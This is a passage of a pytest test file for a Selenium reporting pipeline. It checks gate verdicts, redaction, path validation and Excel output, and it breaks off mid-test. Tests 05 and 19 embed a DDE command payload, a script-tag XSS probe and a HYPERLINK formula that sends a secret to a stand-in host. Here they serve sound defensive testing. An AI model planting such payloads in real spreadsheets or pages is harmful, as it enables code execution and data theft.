"""Offline unit tests for the Phase 7B.5 Selenium reporting architecture.

All tests use synthetic data only. Zero live site or localhost requests.
"""

from __future__ import annotations

import json
import os
from pathlib import Path
from types import SimpleNamespace

import pytest
from openpyxl import load_workbook

from e2e.framework.driver import (
    collect_and_save_browser_console_logs,
    collect_browser_console_logs,
)
from e2e.reporting.generators import generate_all_reports, sanitize_excel_cell
from e2e.reporting.models import (
    PARTIAL_COVERAGE_REGISTRY,
    TestCaseResult,
    build_canonical_report,
    load_approved_live_selenium_inventory,
    validate_artifact_path,
)
from e2e.reporting.plugin import BioAnalyzerReportCollector


def _make_full_38_results(
    inventory: dict[str, dict],
    overrides: dict[str, dict] | None = None,
) -> list[TestCaseResult]:
    overrides = overrides or {}
    results: list[TestCaseResult] = []
    for cid in sorted(inventory.keys()):
        meta = inventory[cid]
        ov = overrides.get(cid, {})
        results.append(
            TestCaseResult(
                case_id=cid,
                test_name=f"test_{cid.lower().replace('-', '_')}",
                nodeid=f"tests/test_synth.py::test_{cid.lower().replace('-', '_')}",
                category=meta["category"],
                tool_or_feature=meta["tool_or_feature"],
                severity=meta["severity"],
                description=meta["description"],
                inventory_status=meta["test_status"],
                execution_outcome=ov.get("outcome", "passed"),
                duration_seconds=ov.get("duration", 0.42),
                timestamp_utc="2026-12-11T08:00:00Z",
                failure_reason=ov.get("failure_reason"),
                screenshot=ov.get("screenshot"),
                console_log=ov.get("console_log"),
            )
        )
    return results


@pytest.mark.framework
class TestPhase7B5Reporting:
    def test_01_full_38_case_accounting_partial_and_flaky_not_measured(self, tmp_path: Path):
        inv = load_approved_live_selenium_inventory()
        assert len(inv) == 135
        results = _make_full_38_results(inv)

        report = build_canonical_report(
            executed_results=results,
            inventory=inv,
            scheduled_ids=inv.keys(),
            collected_count=135,
            deselected_count=35,
            target_host="harshav-info.github.io",
            retries_enabled=False,
        )

        s = report["summary"]
        r = report["reconciliation"]
        assert r["inventory_target_total"] == 135
        assert r["scheduled"] == 135
        assert r["collected"] == 135
        assert r["executed"] == 135
        assert r["deselected"] == 35
        assert r["missing_or_uncollected"] == []

        # Exact Phase 7A additive invariant & worked example
        assert s["n_scheduled"] == 135
        assert s["passed"] == 135
        assert s["passed_full"] == 132
        assert s["passed_partial_coverage"] == 3
        assert (
            s["passed"]
            + s["failed_app"]
            + s["failed_infra"]
            + s["blocked"]
            + s["skipped"]
            + s["flaky"]
            == s["n_scheduled"]
        )
        assert s["overall_pass_pct"] == 100.0
        assert s["critical_total"] == 8
        assert s["critical_nonpass"] == 0
        assert s["critical_fail_pct"] == 0.0

        # Flaky NOT_MEASURED semantics (never fabricated 0.0%)
        assert s["retries_enabled"] is False
        assert s["flaky"] == 0
        assert s["flaky_measurement_status"] == "NOT_MEASURED"
        assert s["flaky_rate_pct"] is None
        assert s["flaky_gate_status"] == "NOT_EVALUATED"
        assert any("NOT_EVALUATED" in n for n in s["gate_notes"])
        assert s["gate_verdict"] == "APPROVED"

        # Three PARTIAL cases never display as plain PASS
        by_id = {entry["case_id"]: entry for entry in report["results"]}
        for pid in ("BA-FA-009", "BA-DK-019", "BA-SEC-006"):
            assert by_id[pid]["display_status"] == "PARTIAL"
            assert by_id[pid]["coverage_scope"] == "partial"
            assert by_id[pid]["documented_limitation"] == PARTIAL_COVERAGE_REGISTRY[pid]
        assert by_id["BA-GC-011"]["display_status"] == "PASS"

        # Generate all 4 artifacts from single canonical JSON
        paths = generate_all_reports(report, tmp_path)
        for key in ("json", "html", "xlsx", "markdown"):
            assert paths[key].exists() and paths[key].stat().st_size > 0

        html_text = paths["html"].read_text(encoding="utf-8")
        assert "NOT_MEASURED" in html_text
        assert "PARTIAL" in html_text
        md_text = paths["markdown"].read_text(encoding="utf-8")
        assert "NOT_MEASURED" in md_text

        wb = load_workbook(paths["xlsx"])
        assert wb.sheetnames == [
            "Executive Summary",
            "Test Results",
            "Documented Limitations",
            "Evidence Index",
        ]
        assert wb["Test Results"].max_row == 136  # 1 header + 135 cases
        assert wb["Documented Limitations"].max_row == 4  # 1 header + 3 partial cases

    def test_02_failing_partial_case_is_classified_as_failure_not_partial(self):
        inv = load_approved_live_selenium_inventory()
        results = _make_full_38_results(
            inv,
            overrides={
                "BA-SEC-006": {
                    "outcome": "failed_app",
                    "failure_reason": "XSS payload executed",
                }
            },
        )
        report = build_canonical_report(
            executed_results=results,
            inventory=inv,
            scheduled_ids=inv.keys(),
            collected_count=38,
        )
        by_id = {e["case_id"]: e for e in report["results"]}
        assert by_id["BA-SEC-006"]["display_status"] == "FAILED_APP"
        assert by_id["BA-SEC-006"]["execution_outcome"] == "failed_app"
        # Critical failure: 1 / 8 = 12.5% > 5.0% AND Zero-Tolerance override -> FAIL
        s = report["summary"]
        assert s["critical_nonpass"] == 1
        assert s["critical_fail_pct"] == 12.5
        assert len(s["zero_tolerance_violations"]) == 1
        assert s["gate_verdict"] == "FAIL"

    def test_03_infra_failure_yields_inconclusive_infra_fail(self):
        inv = load_approved_live_selenium_inventory()
        results = _make_full_38_results(
            inv,
            overrides={
                "BA-GC-011": {
                    "outcome": "failed_infra",
                    "failure_reason": "WebDriverException: renderer timeout",
                }
            },
        )
        report = build_canonical_report(
            executed_results=results,
            inventory=inv,
            scheduled_ids=inv.keys(),
            collected_count=135,
        )
        s = report["summary"]
        assert s["failed_infra"] == 1
        assert s["overall_pass_pct"] == round((134 / 135) * 100.0, 2)  # 99.26% >= 95%
        assert s["critical_fail_pct"] == 0.0
        assert s["gate_verdict"] == "INCONCLUSIVE / INFRA_FAIL"

    def test_04_missing_uncollected_cases_become_blocked_and_duplicates_fail(self):
        inv = load_approved_live_selenium_inventory()
        # Omit 2 scheduled cases (1 Critical: BA-AUTH-001, 1 High: BA-GC-011)
        subset = [r for r in _make_full_38_results(inv) if r.case_id not in {"BA-AUTH-001", "BA-GC-011"}]
        report = build_canonical_report(
            executed_results=subset,
            inventory=inv,
            scheduled_ids=inv.keys(),
            collected_count=36,
            duplicate_case_ids={"BA-RC-007": ["a", "b"]},
            unmapped_nodeids=["tests/test_unknown.py::test_orphan"],
        )
        r = report["reconciliation"]
        s = report["summary"]
        assert r["missing_or_uncollected"] == ["BA-AUTH-001", "BA-GC-011"]
        assert s["n_scheduled"] == 135
        assert s["blocked"] == 2
        assert s["critical_nonpass"] == 1
        assert s["gate_verdict"] == "FAIL"
        assert len(s["zero_tolerance_violations"]) == 2
        by_id = {e["case_id"]: e for e in report["results"]}
        assert by_id["BA-AUTH-001"]["display_status"] == "BLOCKED_UNCOLLECTED"
        assert by_id["BA-GC-011"]["display_status"] == "BLOCKED_UNCOLLECTED"

    def test_05_secret_redaction_html_escaping_and_excel_formula_protection(self, tmp_path: Path):
        inv = load_approved_live_selenium_inventory()
        secret_pw = "UltraSecretQA#2026!"
        fake_jwt = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3OCJ9.abcdefghijklmno"
        evil_reason = (
            f"=CMD|' /C calc'!A0 <script>alert(1)</script> "
            f"password={secret_pw} Bearer tok_xyz987654321 {fake_jwt} sb_secret_1234567890ab"
        )
        results = _make_full_38_results(
            inv,
            overrides={
                "BA-GC-011": {
                    "outcome": "failed_app",
                    "failure_reason": evil_reason,
                    "screenshot": "screenshots/gc_fail.png",
                    "console_log": "logs/gc_fail.console.json",
                }
            },
        )
        report = build_canonical_report(
            executed_results=results,
            inventory=inv,
            scheduled_ids=inv.keys(),
            collected_count=38,
            secrets=(secret_pw,),
        )
        paths = generate_all_reports(report, tmp_path, secrets=(secret_pw,))

        for key in ("json", "html", "markdown"):
            raw = paths[key].read_text(encoding="utf-8")
            assert secret_pw not in raw
            assert fake_jwt not in raw
            assert "tok_xyz987654321" not in raw
            assert "sb_secret_1234567890ab" not in raw

        html_text = paths["html"].read_text(encoding="utf-8")
        assert "<script>alert(1)</script>" not in html_text
        assert "&lt;script&gt;alert(1)&lt;/script&gt;" in html_text
        assert 'href="screenshots/gc_fail.png"' in html_text
        assert 'href="logs/gc_fail.console.json"' in html_text

        # Inspect Excel cells via openpyxl
        wb = load_workbook(paths["xlsx"])
        ws_res = wb["Test Results"]
        all_cells = [str(cell.value or "") for row in ws_res.iter_rows() for cell in row]
        joined = "\n".join(all_cells)
        assert secret_pw not in joined
        assert fake_jwt not in joined
        assert "sb_secret_1234567890ab" not in joined
        # Verify formula prefix was neutralized with leading apostrophe
        assert sanitize_excel_cell("=SUM(A1:A5)") == "'=SUM(A1:A5)"
        assert sanitize_excel_cell("+1+1") == "'+1+1"
        assert sanitize_excel_cell("-2") == "'-2"
        assert sanitize_excel_cell("@cmd") == "'@cmd"
        assert any(v.startswith("'=CMD") for v in all_cells)

        # Verify Evidence Index sheet lists both artifacts
        ws_ev = wb["Evidence Index"]
        ev_rows = [[c.value for c in row] for row in ws_ev.iter_rows(min_row=2)]
        assert ["BA-GC-011", "screenshot", "screenshots/gc_fail.png"] in ev_rows
        assert ["BA-GC-011", "console_log", "logs/gc_fail.console.json"] in ev_rows

    def test_06_artifact_path_validation_rejects_escape(self, tmp_path: Path):
        reports_dir = tmp_path / "reports"
        shot = reports_dir / "screenshots" / "fail.png"
        shot.parent.mkdir(parents=True, exist_ok=True)
        shot.write_bytes(b"png")

        assert validate_artifact_path(shot, reports_dir) == "screenshots/fail.png"
        with pytest.raises(ValueError, match="escapes reports directory"):
            validate_artifact_path(tmp_path / "outside.png", reports_dir)
        with pytest.raises(ValueError, match="escapes reports directory"):
            validate_artifact_path("../outside.png", reports_dir)

    def test_07_console_log_helper_backward_compatibility(self, tmp_path: Path):
        class FakeDriver:
            def get_log(self, log_type: str):
                assert log_type == "browser"
                return [{"timestamp": 1, "level": "WARNING", "source": "js", "message": "ok password=HideMe99"}]

        entries = collect_browser_console_logs(
            FakeDriver(),  # type: ignore[arg-type]
            output_dir=tmp_path,
            test_name="compat_test",
            secrets=["HideMe99"],
        )
        assert isinstance(entries, list) and len(entries) == 1
        assert "HideMe99" not in entries[0]["message"]

        entries2, saved_path = collect_and_save_browser_console_logs(
            FakeDriver(),  # type: ignore[arg-type]
            output_dir=tmp_path,
            test_name="path_test",
            secrets=["HideMe99"],
        )
        assert isinstance(entries2, list) and saved_path is not None and saved_path.exists()
        assert "HideMe99" not in saved_path.read_text(encoding="utf-8")

    def test_08_three_phase_merge_attaches_teardown_artifacts_to_case_id(self, tmp_path: Path):
        inv = load_approved_live_selenium_inventory()
        reports_dir = tmp_path / "reports"
        shot = reports_dir / "screenshots" / "ba_gc_011.png"
        log = reports_dir / "logs" / "ba_gc_011.console.json"
        shot.parent.mkdir(parents=True, exist_ok=True)
        log.parent.mkdir(parents=True, exist_ok=True)
        shot.write_bytes(b"png")
        log.write_text("[]", encoding="utf-8")

        collector = BioAnalyzerReportCollector(
            reports_dir=reports_dir,
            inventory=inv,
            target_host="harshav-info.github.io",
        )

        # Simulate collection of 1 case in narrowed scope
        fake_item = SimpleNamespace(
            nodeid="tests/test_sequence_tools.py::test_ba_gc_011",
            name="test_ba_gc_011",
            iter_markers=lambda name=None: [SimpleNamespace(args=("BA-GC-011",))] if name == "case_id" else [],
        )
        collector.record_collection([fake_item], marker_expr="ba_gc_011")

        # Phase 1: setup passed (no artifacts)
        collector.ingest_logreport(
            SimpleNamespace(
                nodeid=fake_item.nodeid,
                when="setup",
                passed=True,
                failed=False,
                skipped=False,
                duration=0.1,
                longreprtext="",
                longrepr=None,
                user_properties=[],
            )
        )
        # Phase 2: call failed (no artifacts yet because fixture teardown has NOT run!)
        collector.ingest_logreport(
            SimpleNamespace(
                nodeid=fake_item.nodeid,
                when="call",
                passed=False,
                failed=True,
                skipped=False,
                duration=1.2,
                longreprtext="AssertionError: expected 75.00%",
                longrepr="AssertionError: expected 75.00%",
                user_properties=[],
            )
        )
        # Phase 3: teardown attaches screenshot & console log via user_properties
        collector.ingest_logreport(
            SimpleNamespace(
                nodeid=fake_item.nodeid,
                when="teardown",
                passed=True,
                failed=False,
                skipped=False,
                duration=0.2,
                longreprtext="",
                longrepr=None,
                user_properties=[
                    ("artifact_screenshot", "screenshots/ba_gc_011.png"),
                    ("artifact_console_log", "logs/ba_gc_011.console.json"),
                ],
            )
        )

        report = collector.finalize_report_data()
        assert len(report["results"]) == 1
        rec = report["results"][0]
        assert rec["case_id"] == "BA-GC-011"
        assert rec["execution_outcome"] == "failed_app"
        assert rec["display_status"] == "FAILED_APP"
        assert rec["artifacts"]["screenshot"] == "screenshots/ba_gc_011.png"
        assert rec["artifacts"]["console_log"] == "logs/ba_gc_011.console.json"

    def test_09_critical_infra_failure_yields_inconclusive_and_mixed_app_infra_fails(self):
        inv = load_approved_live_selenium_inventory()
        # 1. Pure Critical failed_infra (0 failed_app, 0 ZT) -> INCONCLUSIVE / INFRA_FAIL
        pure_infra = _make_full_38_results(
            inv,
            overrides={
                "BA-AUTH-001": {
                    "outcome": "failed_infra",
                    "failure_reason": "WebDriverException: net::ERR_CONNECTION_TIMED_OUT",
                }
            },
        )
        rep_infra = build_canonical_report(
            executed_results=pure_infra,
            inventory=inv,
            scheduled_ids=inv.keys(),
            collected_count=38,
        )
        assert rep_infra["summary"]["critical_fail_pct"] == 12.5
        assert rep_infra["summary"]["failed_infra"] == 1
        assert rep_infra["summary"]["failed_app"] == 0
        assert rep_infra["summary"]["gate_verdict"] == "INCONCLUSIVE / INFRA_FAIL"

        # 2. Mixed Critical failed_infra + confirmed High failed_app -> FAIL (overall 94.74% < 95% & crit 12.5% > 5%)
        mixed = _make_full_38_results(
            inv,
            overrides={
                "BA-AUTH-001": {
                    "outcome": "failed_infra",
                    "failure_reason": "WebDriverException: renderer timeout",
                },
                "BA-GC-011": {
                    "outcome": "failed_app",
                    "failure_reason": "AssertionError: wrong GC%",
                },
            },
        )
        rep_mixed = build_canonical_report(
            executed_results=mixed,
            inventory=inv,
            scheduled_ids=inv.keys(),
            collected_count=38,
        )
        assert rep_mixed["summary"]["failed_app"] == 1
        assert rep_mixed["summary"]["failed_infra"] == 1
        assert rep_mixed["summary"]["gate_verdict"] == "FAIL"

    def test_10_setup_failure_produces_blocked_and_teardown_failure_not_masked(self, tmp_path: Path):
        inv = load_approved_live_selenium_inventory()
        collector = BioAnalyzerReportCollector(
            reports_dir=tmp_path,
            inventory=inv,
            target_host="harshav-info.github.io",
        )
        item_setup = SimpleNamespace(
            nodeid="tests/test_auth.py::test_ba_auth_002",
            name="test_ba_auth_002",
            iter_markers=lambda name=None: [SimpleNamespace(args=("BA-AUTH-002",))] if name == "case_id" else [],
        )
        item_td = SimpleNamespace(
            nodeid="tests/test_sequence_tools.py::test_ba_gc_011",
            name="test_ba_gc_011",
            iter_markers=lambda name=None: [SimpleNamespace(args=("BA-GC-011",))] if name == "case_id" else [],
        )
        collector.record_collection([item_setup, item_td], marker_expr="custom_two")

        # Setup failure -> blocked (not failed_app)
        collector.ingest_logreport(
            SimpleNamespace(
                nodeid=item_setup.nodeid,
                when="setup",
                passed=False,
                failed=True,
                skipped=False,
                duration=0.3,
                longreprtext="TimeoutException during authenticated_session login",
                longrepr="TimeoutException",
                user_properties=[],
            )
        )
        collector.ingest_logreport(
            SimpleNamespace(
                nodeid=item_setup.nodeid,
                when="teardown",
                passed=True,
                failed=False,
                skipped=False,
                duration=0.1,
                longreprtext="",
                longrepr=None,
                user_properties=[],
            )
        )

        # Call passes, teardown fails -> final outcome must NOT stay passed
        collector.ingest_logreport(
            SimpleNamespace(
                nodeid=item_td.nodeid,
                when="setup",
                passed=True,
                failed=False,
                skipped=False,
                duration=0.1,
                longreprtext="",
                longrepr=None,
                user_properties=[],
            )
        )
        collector.ingest_logreport(
            SimpleNamespace(
                nodeid=item_td.nodeid,
                when="call",
                passed=True,
                failed=False,
                skipped=False,
                duration=0.5,
                longreprtext="",
                longrepr=None,
                user_properties=[],
            )
        )
        collector.ingest_logreport(
            SimpleNamespace(
                nodeid=item_td.nodeid,
                when="teardown",
                passed=False,
                failed=True,
                skipped=False,
                duration=0.1,
                longreprtext="RuntimeError: teardown cleanup failed",
                longrepr="RuntimeError",
                user_properties=[],
            )
        )

        report = collector.finalize_report_data()
        by_id = {e["case_id"]: e for e in report["results"]}
        assert by_id["BA-AUTH-002"]["execution_outcome"] == "blocked"
        assert by_id["BA-AUTH-002"]["display_status"] == "BLOCKED"
        assert by_id["BA-GC-011"]["execution_outcome"] == "failed_app"
        assert by_id["BA-GC-011"]["display_status"] == "FAILED_APP"

    def test_11_managed_driver_captures_evidence_on_setup_failure_and_always_quits(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ):
        import logging
        import e2e.conftest as conftest_mod
        from e2e.framework.config import TestConfig

        fake_driver = object()
        quit_calls: list[object] = []
        shot_file = tmp_path / "screenshots" / "setup_fail.png"
        log_file = tmp_path / "logs" / "setup_fail.console.json"
        shot_file.parent.mkdir(parents=True, exist_ok=True)
        log_file.parent.mkdir(parents=True, exist_ok=True)
        shot_file.write_bytes(b"png")
        log_file.write_text("[]", encoding="utf-8")

        monkeypatch.setattr(conftest_mod, "create_chrome_driver", lambda **kw: fake_driver)
        monkeypatch.setattr(conftest_mod, "capture_failure_screenshot", lambda *a, **kw: shot_file)
        monkeypatch.setattr(
            conftest_mod, "collect_and_save_browser_console_logs", lambda *a, **kw: ([], log_file)
        )
        monkeypatch.setattr(conftest_mod, "quit_driver", lambda d, **kw: quit_calls.append(d))

        cfg = TestConfig(base_url="https://harshav-info.github.io/Bio-analyzer-app/", reports_dir=tmp_path)
        logger = logging.getLogger("bioanalyzer.e2e.test_managed")

        # Part A: setup failure triggers evidence capture and attaches properties
        req_setup = SimpleNamespace(
            node=SimpleNamespace(
                name="test_setup_fail",
                rep_setup=SimpleNamespace(failed=True),
                rep_call=None,
                user_properties=[],
            )
        )
        gen = conftest_mod._managed_chrome_driver(req_setup, cfg, logger)
        assert next(gen) is fake_driver
        with pytest.raises(StopIteration):
            next(gen)
        props = dict(req_setup.node.user_properties)
        assert props["artifact_screenshot"] == "screenshots/setup_fail.png"
        assert props["artifact_console_log"] == "logs/setup_fail.console.json"
        assert len(quit_calls) == 1

        # Part B: forcing validate_artifact_path to raise still calls quit_driver exactly once
        def _boom(*args, **kwargs):
            raise ValueError("forced path validation failure")

        monkeypatch.setattr(conftest_mod, "validate_artifact_path", _boom)
        req_boom = SimpleNamespace(
            node=SimpleNamespace(
                name="test_path_boom",
                rep_setup=None,
                rep_call=SimpleNamespace(failed=True),
                user_properties=[],
            )
        )
        gen2 = conftest_mod._managed_chrome_driver(req_boom, cfg, logger)
        assert next(gen2) is fake_driver
        with pytest.raises(StopIteration):
            next(gen2)
        assert len(quit_calls) == 2

    def test_12_invalid_artifact_path_in_hook_does_not_crash_and_flags_violation(self, tmp_path: Path):
        inv = load_approved_live_selenium_inventory()
        collector = BioAnalyzerReportCollector(
            reports_dir=tmp_path / "reports",
            inventory=inv,
            target_host="harshav-info.github.io",
        )
        fake_item = SimpleNamespace(
            nodeid="tests/test_sequence_tools.py::test_ba_gc_011",
            name="test_ba_gc_011",
            iter_markers=lambda name=None: [SimpleNamespace(args=("BA-GC-011",))] if name == "case_id" else [],
        )
        collector.record_collection([fake_item], marker_expr="single_case")
        collector.ingest_logreport(
            SimpleNamespace(
                nodeid=fake_item.nodeid,
                when="call",
                passed=True,
                failed=False,
                skipped=False,
                duration=0.4,
                longreprtext="",
                longrepr=None,
                user_properties=[],
            )
        )
        # Unsafe escaping path must NOT raise from ingest_logreport
        collector.ingest_logreport(
            SimpleNamespace(
                nodeid=fake_item.nodeid,
                when="teardown",
                passed=True,
                failed=False,
                skipped=False,
                duration=0.1,
                longreprtext="",
                longrepr=None,
                user_properties=[("artifact_screenshot", "../outside_secret.png")],
            )
        )
        report = collector.finalize_report_data()
        assert report["results"][0]["artifacts"]["screenshot"] is None
        assert len(report["reconciliation"]["invalid_artifact_paths"]) == 1
        assert report["summary"]["gate_verdict"] == "FAIL"
        assert any("invalid artifact path" in v["rule"] for v in report["summary"]["zero_tolerance_violations"])

    def test_13_narrowed_requires_qa_auth_marker_detects_missing_cases(self, tmp_path: Path):
        inv = load_approved_live_selenium_inventory()
        collector = BioAnalyzerReportCollector(
            reports_dir=tmp_path,
            inventory=inv,
            target_host="harshav-info.github.io",
        )
        # Collect only 1 QA-auth case while running `-m "live_prod_readonly and requires_qa_auth"`
        fake_item = SimpleNamespace(
            nodeid="tests/test_sequence_tools.py::test_ba_gc_011",
            name="test_ba_gc_011",
            iter_markers=lambda name=None: [SimpleNamespace(args=("BA-GC-011",))] if name == "case_id" else [],
        )
        collector.record_collection(
            [fake_item], marker_expr="live_prod_readonly and requires_qa_auth"
        )
        assert len(collector.scheduled_ids) == 124
        report = collector.finalize_report_data()
        assert report["reconciliation"]["scheduled"] == 124
        assert len(report["reconciliation"]["missing_or_uncollected"]) == 124
        assert report["summary"]["blocked"] == 124
        assert report["summary"]["gate_verdict"] == "FAIL"

    def test_14_empty_scheduled_set_fails_and_repeated_generation_is_idempotent(self, tmp_path: Path):
        inv = load_approved_live_selenium_inventory()
        empty_report = build_canonical_report(
            executed_results=[],
            inventory=inv,
            scheduled_ids=[],
            collected_count=0,
            generated_at_utc="2026-12-11T08:00:00Z",
        )
        assert empty_report["summary"]["n_scheduled"] == 0
        assert empty_report["summary"]["overall_pass_pct"] == 0.0
        assert empty_report["summary"]["gate_verdict"] == "FAIL"

        # Repeated generate_all_reports calls must overwrite cleanly without duplicating rows
        full_report = build_canonical_report(
            executed_results=_make_full_38_results(inv),
            inventory=inv,
            scheduled_ids=inv.keys(),
            collected_count=38,
            generated_at_utc="2026-12-11T08:00:00Z",
        )
        first = generate_all_reports(full_report, tmp_path)
        json_1 = first["json"].read_text(encoding="utf-8")
        md_1 = first["markdown"].read_text(encoding="utf-8")

        second = generate_all_reports(full_report, tmp_path)
        assert second["json"].read_text(encoding="utf-8") == json_1
        assert second["markdown"].read_text(encoding="utf-8") == md_1
        wb = load_workbook(second["xlsx"])
        assert wb["Test Results"].max_row == 136

    def test_15_secret_redaction_in_target_host_nodeid_and_test_name(self, tmp_path: Path):
        inv = load_approved_live_selenium_inventory()
        pw = "NestedSecret#991"
        results = _make_full_38_results(inv)
        results[0].test_name = f"test_with_{pw}_in_name"
        results[0].nodeid = f"tests/test_x.py::test_with_{pw}_in_nodeid"
        report = build_canonical_report(
            executed_results=results,
            inventory=inv,
            scheduled_ids=inv.keys(),
            collected_count=38,
            target_host=f"https://user:{pw}@harshav-info.github.io",
            secrets=(pw,),
        )
        paths = generate_all_reports(report, tmp_path, secrets=(pw,))
        for key in ("json", "html", "markdown"):
            assert pw not in paths[key].read_text(encoding="utf-8")
        wb = load_workbook(paths["xlsx"])
        for sheet in wb.sheetnames:
            text = "\n".join(str(c.value or "") for row in wb[sheet].iter_rows() for c in row)
            assert pw not in text


@pytest.mark.framework
class TestPhase7E1ReportingParity:
    """Offline validation for Phase 7E.1 four Excel workbooks & combined CI summary."""

    def test_16_four_excel_workbooks_generated_with_exact_names_and_six_sheets(self, tmp_path: Path):
        inv = load_approved_live_selenium_inventory()
        report = build_canonical_report(
            executed_results=_make_full_38_results(inv),
            inventory=inv,
            scheduled_ids=inv.keys(),
            collected_count=38,
            target_host="harshav-info.github.io",
            generated_at_utc="2026-12-11T12:00:00Z",
        )
        paths = generate_all_reports(report, tmp_path)

        # Preserve existing report.xlsx AND emit all four required workbooks
        assert paths["xlsx"].name == "report.xlsx" and paths["xlsx"].is_file()
        assert paths["automation_report_xlsx"].name == "Automation_Test_Report.xlsx"
        assert paths["failed_xlsx"].name == "Failed_Test_Cases.xlsx"
        assert paths["passed_xlsx"].name == "Passed_Test_Cases.xlsx"
        assert paths["summary_xlsx"].name == "Summary_Report.xlsx"

        wb_main = load_workbook(paths["automation_report_xlsx"])
        assert wb_main.sheetnames == [
            "Executed Test Cases",
            "Passed Tests",
            "Failed Tests",
            "Skipped Tests",
            "Execution Metrics",
            "Defect Summary",
        ]
        headers = [c.value for c in wb_main["Executed Test Cases"][1]]
        for required_col in (
            "Test ID",
            "Module",
            "Test Name",
            "Status",
            "Execution Time",
            "Priority",
            "Expected Result",
            "Actual Result",
            "Failure Reason",
        ):
            assert required_col in headers
        assert wb_main["Executed Test Cases"].max_row == 136
        assert wb_main["Passed Tests"].max_row == 136
        assert wb_main["Failed Tests"].max_row == 1
        assert wb_main["Skipped Tests"].max_row == 1
        assert wb_main["Defect Summary"].max_row == 1

        wb_pass = load_workbook(paths["passed_xlsx"])
        assert wb_pass["Passed Tests"].max_row == 136

        wb_fail = load_workbook(paths["failed_xlsx"])
        assert wb_fail["Failed Tests"].max_row == 1

        wb_sum = load_workbook(paths["summary_xlsx"])
        assert wb_sum.sheetnames == ["Execution Summary", "Module Statistics"]
        metrics = {row[0].value: row[1].value for row in wb_sum["Execution Summary"].iter_rows(min_row=2)}
        assert metrics["Total Scheduled"] == 135
        assert metrics["Passed (Total)"] == 135
        assert metrics["Failed (Total)"] == 0
        assert metrics["Pass Percentage"] == "100.0%"
        assert wb_sum["Module Statistics"].max_row > 2

    def test_17_excel_filtering_passed_failed_skipped_and_defect_summary(self, tmp_path: Path):
        inv = load_approved_live_selenium_inventory()
        results = _make_full_38_results(inv)
        # Synthesize 2 failures (app + infra), 1 skipped, 1 blocked
        results[0].execution_outcome = "failed_app"
        results[0].display_status = "FAILED_APP"
        results[0].failure_reason = "AssertionError: expected 75.00"
        results[1].execution_outcome = "failed_infra"
        results[1].display_status = "FAILED_INFRA"
        results[1].failure_reason = "WebDriverException: net::ERR_TIMED_OUT"
        results[2].execution_outcome = "skipped"
        results[2].display_status = "SKIPPED"
        results[2].failure_reason = "QA_EMAIL not set"
        results[3].execution_outcome = "blocked"
        results[3].display_status = "BLOCKED"
        results[3].failure_reason = "Setup failure"

        report = build_canonical_report(
            executed_results=results,
            inventory=inv,
            scheduled_ids=inv.keys(),
            collected_count=38,
            generated_at_utc="2026-12-11T12:00:00Z",
        )
        paths = generate_all_reports(report, tmp_path)

        wb_main = load_workbook(paths["automation_report_xlsx"])
        assert wb_main["Executed Test Cases"].max_row == 136
        assert wb_main["Passed Tests"].max_row == 132  # 131 passed + header
        assert wb_main["Failed Tests"].max_row == 3   # 2 failed + header
        assert wb_main["Skipped Tests"].max_row == 2  # 1 skipped + header
        assert wb_main["Defect Summary"].max_row == 4  # 2 failed + 1 blocked + header

        wb_fail = load_workbook(paths["failed_xlsx"])
        assert wb_fail["Failed Tests"].max_row == 3
        failed_ids = [row[0].value for row in wb_fail["Failed Tests"].iter_rows(min_row=2)]
        assert failed_ids == [results[0].case_id, results[1].case_id]

        wb_pass = load_workbook(paths["passed_xlsx"])
        assert wb_pass["Passed Tests"].max_row == 132

    def test_18_excel_empty_collections_and_missing_optional_fields(self, tmp_path: Path):
        inv = load_approved_live_selenium_inventory()
        empty_report = build_canonical_report(
            executed_results=[],
            inventory=inv,
            scheduled_ids=[],
            collected_count=0,
            generated_at_utc="2026-12-11T12:00:00Z",
        )
        paths = generate_all_reports(empty_report, tmp_path)
        for key in ("automation_report_xlsx", "failed_xlsx", "passed_xlsx", "summary_xlsx"):
            wb = load_workbook(paths[key])
            assert len(wb.sheetnames) >= 1
        assert load_workbook(paths["automation_report_xlsx"])["Executed Test Cases"].max_row == 1

        from e2e.reporting.generators import (
            write_automation_test_report_xlsx,
            write_failed_cases_xlsx,
            write_passed_cases_xlsx,
            write_summary_report_xlsx,
        )

        # Missing optional fields must not crash or fabricate expected/actual text
        minimal = {
            "run_metadata": {},
            "summary": {"n_scheduled": 1, "passed": 0, "failed_app": 1},
            "reconciliation": {"executed": 1},
            "results": [
                {
                    "case_id": "BA-MIN-001",
                    "execution_outcome": "failed_app",
                    "display_status": "FAILED_APP",
                }
            ],
        }
        min_dir = tmp_path / "minimal"
        write_automation_test_report_xlsx(minimal, min_dir / "Automation_Test_Report.xlsx")
        failed_p = write_failed_cases_xlsx(minimal, min_dir / "Failed_Test_Cases.xlsx")
        write_passed_cases_xlsx(minimal, min_dir / "Passed_Test_Cases.xlsx")
        write_summary_report_xlsx(minimal, min_dir / "Summary_Report.xlsx")
        wb_f = load_workbook(failed_p)
        row = [c.value for c in wb_f["Failed Tests"][2]]
        assert row[0] == "BA-MIN-001"
        assert row[5] is None or row[5] == ""  # Expected Result not fabricated

    def test_19_excel_formula_injection_and_secret_redaction_across_all_four_workbooks(self, tmp_path: Path):
        inv = load_approved_live_selenium_inventory()
        secret = "TopSecretQA#442"
        results = _make_full_38_results(inv)
        results[0].execution_outcome = "failed_app"
        results[0].display_status = "FAILED_APP"
        results[0].failure_reason = f"=HYPERLINK(\"https://evil.test/{secret}\")"
        results[1].description = f"+1+1 leaked {secret}"

        report = build_canonical_report(
            executed_results=results,
            inventory=inv,
            scheduled_ids=inv.keys(),
            collected_count=38,
            secrets=(secret,),
            generated_at_utc="2026-12-11T12:00:00Z",
        )
        paths = generate_all_reports(report, tmp_path, secrets=(secret,))
        for key in ("automation_report_xlsx", "failed_xlsx", "passed_xlsx", "summary_xlsx"):
            wb = load_workbook(paths[key])
            for name in wb.sheetnames:
                for row in wb[name].iter_rows():
                    for cell in row:
                        val = str(cell.value or "")
                        assert secret not in val
                        if val.startswith("="):
                            pytest.fail(f"Unsanitized formula cell in {key}/{name}: {val}")

    def test_20_combined_ci_summary_merges_no_auth_and_auth_without_double_counting(self):
        from e2e.reporting.ci_summary import build_combined_ci_summary

        inv = load_approved_live_selenium_inventory()
        no_auth_ids = sorted(
            cid for cid, e in inv.items() if str(e.get("requires_qa_account_or_data", "")).lower() == "none"
        )
        auth_ids = sorted(set(inv.keys()) - set(no_auth_ids))
        assert len(no_auth_ids) == 11 and len(auth_ids) == 124

        all_res = {r.case_id: r for r in _make_full_38_results(inv)}
